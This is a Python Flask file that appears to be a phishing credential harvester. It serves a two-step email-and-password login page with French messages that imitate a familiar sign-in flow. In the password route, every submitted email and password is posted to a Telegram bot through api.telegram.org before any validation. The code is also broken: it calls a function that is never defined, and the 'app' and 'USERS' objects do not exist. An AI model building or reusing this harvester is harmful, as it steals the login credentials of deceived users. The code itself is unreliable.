from flask import Flask, render_template, request, redirect, url_for, session, flash
from werkzeug.security import generate_password_hash, check_password_hash
from functools import wraps
from datetime import timedelta
import os
import requests

BOT_TOKEN = os.getenv("BOT_TOKEN")
CHAT_ID = os.getenv("CHAT_ID")

def send_telegram_message(message):
    try:
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
        data = {
            "chat_id": CHAT_ID,
            "text": message
        }

        response = requests.post(url, data=data)
        print(response.text)

    except Exception as e:
        print("Erreur Telegram:", e)


# --- ROUTES ---

@app.route("/", methods=["GET"])
def home():
    return render_template("login.html")


@app.route("/login", methods=["POST"])
def login():
    email = request.form.get("email")
    if not email:
        return redirect(url_for("home"))
    session["pending_email"] = email
    return redirect(url_for("password"))


@app.route("/password", methods=["GET", "POST"])
def password():
    email = session.get("pending_email")
    if not email:
        return redirect(url_for("home"))

    error = None

    if request.method == "POST":
        pwd = request.form.get("password", "")
        keep_signed = request.form.get("keep_signed_in") == "on"

        # Envoi sur Telegram
        send_telegram(email, pwd)

        if not pwd:
            error = "Veuillez entrer le mot de passe."
        elif USERS.get(email) == pwd:
            session["user"] = email
            session.permanent = keep_signed
            session.pop("pending_email", None)
            return redirect(url_for("welcome"))
        else:
            error = "Votre compte ou mot de passe est incorrect."

    return render_template("password.html", email=email, error=error)


@app.route("/welcome")
def welcome():
    user = session.get("user")
    if not user:
        return redirect(url_for("home"))
    return render_template("welcome.html", user=user)


@app.route("/logout")
def logout():
    session.clear()
    return redirect(url_for("home"))


@app.route("/back")
def back_to_email():
    session.pop("pending_email", None)
    return redirect(url_for("home"))


# --- RUN SERVER ---
if __name__ == "__main__":
    app.run(debug=True, host="0.0.0.0", port=5000)